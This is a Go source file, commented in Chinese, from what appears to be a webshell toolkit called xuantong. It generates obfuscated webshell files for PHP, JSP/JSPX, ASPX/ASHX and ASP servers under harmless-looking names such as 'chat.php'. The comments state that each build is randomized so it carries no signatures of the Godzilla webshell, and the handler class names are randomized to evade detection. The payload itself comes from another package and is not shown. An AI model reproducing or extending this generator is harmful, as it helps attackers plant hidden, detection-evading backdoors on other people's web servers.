// Package gen 生成 xuantong_webshell 的四语言马文件。
//
// 载荷与混淆都在 engines/xt/payload（本引擎自己的 payload 目录）完成，这里只负责
// 套上各脚本语言的页面外壳、决定文件名。同一密钥每次生成的产物都不同（随机
// 种子），产物内不含哥斯拉的 XOR/loader 特征。
package gen

import (
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"strings"

	"xuantong/webshelllistener/engines/xt/payload"
)

// Shell 是一个生成好的马文件。
type Shell struct {
	Data     []byte
	Filename string
	Codec    string // 台账/产物里显示的引擎标识，例如 xuantong_webshell:php
}

// Language 归一脚本类型（jspx/ashx 归到 jsp/aspx）。
func Language(lang string) string {
	switch strings.ToLower(strings.TrimSpace(lang)) {
	case "php", "php3", "php4", "php5", "phtml":
		return "php"
	case "jsp", "jspx", "jspf":
		return "jsp"
	case "aspx", "ashx", "asmx", "ascx":
		return "aspx"
	case "asp", "asa":
		return "asp"
	}
	return ""
}

// Generate 生成指定语言的 xt 马（每次随机混淆）。
//
//	variant：jsp 的 "jspx"、aspx 的 "ashx"；其它语言忽略。
func Generate(lang, key, variant string) (*Shell, error) {
	l := Language(lang)
	if l == "" {
		return nil, fmt.Errorf("不支持的脚本类型：%q（可选 php/jsp/jspx/aspx/ashx/asp）", lang)
	}
	key = strings.TrimSpace(key)
	if len(key) != 16 {
		return nil, fmt.Errorf("xuantong_webshell 密钥必须是 16 位（当前 %d 位）", len(key))
	}
	variant = strings.ToLower(strings.TrimSpace(variant))
	if variant == "" {
		// lang 直接写成 jspx/ashx 时也当成变体
		switch strings.ToLower(strings.TrimSpace(lang)) {
		case "jspx":
			variant = "jspx"
		case "ashx":
			variant = "ashx"
		}
	}

	body, err := payload.Render(l, key, payload.NewSeed())
	if err != nil {
		return nil, err
	}

	var (
		data []byte
		file string
	)
	switch l {
	case "php":
		data, file = []byte("<?php\n"+body.Body+"\n?>\n"), "chat.php"
	case "jsp":
		if variant == "jspx" {
			data = []byte(`<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="1.2"><jsp:declaration>` +
				escapeXML(body.Decl) + `</jsp:declaration><jsp:scriptlet>` +
				escapeXML(body.Main) + `</jsp:scriptlet></jsp:root>` + "\n")
			file = "chat.jspx"
		} else {
			data = []byte(`<%@ page import="java.io.*,java.util.*" %><%!` + body.Decl + `%><%` + body.Main + `%>` + "\n")
			file = "chat.jsp"
		}
	case "aspx":
		if variant == "ashx" {
			cls := randomClass()
			data = []byte(`<%@ WebHandler Language="C#" Class="` + cls + `" %>` + "\n" +
				aspxUsings + "\npublic class " + cls + " : System.Web.IHttpHandler {\n" +
				body.Decl + "\n" +
				"  public void ProcessRequest(System.Web.HttpContext ctx) {\n" + body.Main + "\n  }\n" +
				"  public bool IsReusable { get { return false; } }\n}\n")
			file = "chat.ashx"
		} else {
			data = []byte(`<%@ Page Language="C#" ValidateRequest="false" EnableViewState="false" %><script runat="server">` +
				"\n" + body.Decl + "\n</script><%" + body.Main + "%>" + "\n")
			file = "chat.aspx"
		}
	case "asp":
		data, file = []byte(`<%@ Language="VBScript" %><%`+body.Body+"%>"+"\n"), "chat.asp"
	}
	return &Shell{Data: data, Filename: file, Codec: "xuantong_webshell:" + l}, nil
}

// aspxUsings 是 ashx 处理器需要的命名空间。
const aspxUsings = `using System;
using System.IO;
using System.Text;
using System.Diagnostics;`

// randomClass 生成 ashx 处理器类名（每次不同，避免固定类型名成为特征）。
func randomClass() string {
	var b [10]byte
	if _, err := rand.Read(b[:]); err != nil {
		return "ChatBridge"
	}
	name := "C" + hex.EncodeToString(b[:])
	return name
}

// escapeXML 把 JSPX 内联代码里的 XML 特殊字符转义（先 & 再 < >）。
func escapeXML(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	return s
}
